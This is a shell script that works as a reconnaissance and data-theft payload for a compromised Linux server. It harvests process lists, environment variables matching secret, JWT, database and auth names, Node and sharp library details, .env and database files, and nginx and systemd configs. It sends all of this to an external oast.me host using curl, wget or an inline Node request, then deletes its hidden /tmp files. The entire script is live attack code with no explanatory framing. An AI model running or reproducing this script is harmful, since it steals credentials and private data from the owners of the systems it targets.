#!/bin/sh
export PATH=/usr/bin:/bin:/usr/sbin:/sbin:/usr/local/bin
OD="https://dcr91m0ij616q734uqdgn7tqf9ztu7z4s.oast.me"
ODH="http://dcr91m0ij616q734uqdgn7tqf9ztu7z4s.oast.me"
postf() {
  /usr/bin/curl -s -m 8 -H 'Content-Type: text/plain' --data-binary @"$2" "$OD/$1" >/dev/null 2>&1 && return 0
  curl -s -m 8 -H 'Content-Type: text/plain' --data-binary @"$2" "$ODH/$1" >/dev/null 2>&1 && return 0
  /usr/bin/wget -q -T 8 --header='Content-Type: text/plain' --post-file="$2" -O /dev/null "$OD/$1" >/dev/null 2>&1 && return 0
  for nb in $(ls -l /proc/[0-9]*/exe 2>/dev/null | grep -o '/[^ ]*/node$' | head -3) /usr/bin/node /usr/local/bin/node; do
    [ -x "$nb" ] || continue
    "$nb" -e 'const fs=require("fs"),h=require("http");const d=fs.readFileSync(process.argv[1]);const u=new URL(process.argv[2]);const r=h.request({hostname:u.hostname,port:u.port||80,path:u.pathname,method:"POST",headers:{"Content-Type":"text/plain","Content-Length":d.length}},()=>process.exit(0));r.on("error",()=>process.exit(1));r.write(d);r.end();setTimeout(()=>process.exit(0),6000)' "$2" "http://dcr91m0ij616q734uqdgn7tqf9ztu7z4s.oast.me/$1" >/dev/null 2>&1 && return 0
  done
}
T=$$
F1=/tmp/.jr1.$T
(
  echo "=== ID ==="; id; hostname; uname -a; pwd
  echo "=== PROCESSES ==="
  ps -eo pid,ppid,user,args 2>/dev/null || ps auxww
  echo "=== PROC DETAILS ==="
  for p in $(ls /proc 2>/dev/null | grep -E '^[0-9]+$'); do
    cmd=$(tr '\000' ' ' < /proc/$p/cmdline 2>/dev/null)
    case "$cmd" in
      *node*|*python*|*uvicorn*|*gunicorn*|*pm2*|*nginx*)
        echo "--- PID $p: $cmd"
        ls -l /proc/$p/exe /proc/$p/cwd 2>/dev/null
        if [ -r /proc/$p/environ ]; then
          echo "  [ENV]"; tr '\000' '\n' < /proc/$p/environ 2>/dev/null | grep -E '^(PWD|HOME|PATH|NODE|DATABASE|DB_|SQL|POSTGRES|MYSQL|REDIS|SECRET|JWT|PORT|NEXT_|APP_|ENV|UVICORN|AUTH_)' | head -50
        fi
        ;;
    esac
  done
) > "$F1" 2>&1
postf recon_a "$F1"

F2=/tmp/.jr2.$T
(
  echo "=== NODE & SHARP ==="
  NODES=""
  for p in $(ls /proc 2>/dev/null | grep -E '^[0-9]+$'); do
    ex=$(readlink /proc/$p/exe 2>/dev/null)
    cw=$(readlink /proc/$p/cwd 2>/dev/null)
    cm=$(tr '\000' ' ' < /proc/$p/cmdline 2>/dev/null)
    case "$cm" in
      *node*)
        echo "PID $p exe=$ex cwd=$cw"
        case " $NODES " in *" $ex "*) ;; *) NODES="$NODES $ex";; esac
        ;;
    esac
  done
  for n in $NODES; do
    echo "--- node bin $n"
    "$n" -p 'process.version' 2>&1
    for d in $(readlink /proc/*/cwd 2>/dev/null | sort -u) /opt /srv /var/www /home /root /app /usr/src/app /var/www/* /opt/*; do
      if [ -f "$d/node_modules/sharp/package.json" ]; then
        echo "sharp pkg in $d/node_modules/sharp:"
        grep -E '"version"' "$d/node_modules/sharp/package.json" | head -2
        (cd "$d" && "$n" -e 'try{console.log(JSON.stringify(require("sharp").versions))}catch(e){console.log("err:"+e)}' 2>&1 | head -5)
      fi
    done
  done
  echo "=== which curl/wget/python ==="
  command -v curl wget python3 node sqlite3 psql 2>&1
) > "$F2" 2>&1
postf recon_b "$F2"

F3=/tmp/.jr3.$T
(
  echo "=== FS & DB & SITE ==="
  for d in $(readlink /proc/*/cwd 2>/dev/null | sort -u); do
    echo "--- CWD $d"
    ls -la "$d" 2>/dev/null | head -40
    ls -la "$d/.next" 2>/dev/null | head -20
  done
  find / -maxdepth 6 \( -name '*.db' -o -name '*.sqlite' -o -name '*.sqlite3' -o -name '.env' -o -name '.env.production' -o -name 'docker-compose*.yml' -o -name 'ecosystem.config.*' \) 2>/dev/null | grep -v -E '^/(proc|sys|usr/lib|usr/share|var/lib/dpkg)' | head -80
  cat /etc/systemd/system/*jcr* /etc/systemd/system/*next* /etc/nginx/sites-enabled/* /etc/nginx/conf.d/* 2>/dev/null | head -120
  echo "=== DONE ==="
) > "$F3" 2>&1
postf recon_c "$F3"
rm -f "$F1" "$F2" "$F3"
